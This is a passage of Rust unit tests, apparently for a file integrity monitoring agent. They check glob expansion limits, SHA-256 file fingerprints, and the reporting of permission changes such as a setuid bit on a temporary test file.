            std::fs::write(d.join(format!("f{}", i)), "").unwrap();
        }
        assert_eq!(
            expand(&format!("{}/*", d.to_string_lossy())).len(),
            MAX_DIR_ENTRIES
        );
        let _ = std::fs::remove_dir_all(&d);
    }

    #[test]
    fn fingerprint_values() {
        let d = tmpdir("fp");
        let f = d.join("x");
        assert_eq!(fingerprint(&f), ABSENT);
        std::fs::write(&f, "").unwrap();
        assert_eq!(
            split_fp(&fingerprint(&f)).0,
            "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855"
        );
        std::fs::write(&f, "abc").unwrap();
        let a = fingerprint(&f);
        assert_eq!(
            split_fp(&a).0,
            "ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad"
        );
        std::fs::write(&f, "abd").unwrap();
        assert_ne!(fingerprint(&f), a, "one byte changes the fingerprint");
        std::fs::write(&f, "abc").unwrap();
        assert_eq!(fingerprint(&f), a, "same content, same fingerprint");
        // Content larger than the read buffer is hashed fully.
        let big = vec![b'z'; 65536 * 2 + 7];
        std::fs::write(&f, &big).unwrap();
        let mut big2 = big.clone();
        *big2.last_mut().unwrap() = b'y';
        let h1 = fingerprint(&f);
        std::fs::write(&f, &big2).unwrap();
        assert_ne!(fingerprint(&f), h1);
        assert_eq!(fingerprint(&d), "dir");
        let _ = std::fs::remove_dir_all(&d);
    }

    #[cfg(unix)]
    #[test]
    fn mode_and_owner_changes_are_reported_and_old_fingerprints_upgrade_quietly() {
        use std::os::unix::fs::PermissionsExt;
        let d = std::env::temp_dir().join(format!("tripvex-fim-mode-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&d);
        std::fs::create_dir_all(&d).unwrap();
        let f = d.join("tool");
        std::fs::write(&f, b"#!/bin/sh\n").unwrap();
        std::fs::set_permissions(&f, std::fs::Permissions::from_mode(0o755)).unwrap();
        let wt = w("x", "fim.watched", Severity::High, "watched file");
        let mut st = State::default();
        let mut out = Vec::new();
        // A fingerprint from an older agent (content only): no alert.
        let content = split_fp(&fingerprint(&f)).0.to_string();
        st.files.insert(f.to_string_lossy().to_string(), content);
        check_file(&wt, &f, &mut st, &mut out);
        assert!(
            out.is_empty(),
            "upgrading the stored fingerprint must be quiet"
        );
        // chmod u+s: same content, reported.
        std::fs::set_permissions(&f, std::fs::Permissions::from_mode(0o4755)).unwrap();
        check_file(&wt, &f, &mut st, &mut out);
        assert_eq!(out.len(), 1);
        assert!(
            out[0].evidence["change"].contains("setuid"),
            "{:?}",
            out[0].evidence
        );
        out.clear();
        std::fs::set_permissions(&f, std::fs::Permissions::from_mode(0o777)).unwrap();
        check_file(&wt, &f, &mut st, &mut out);
        assert!(out[0].evidence["change"].starts_with("permissions changed"));
        let _ = std::fs::remove_dir_all(&d);
    }
}
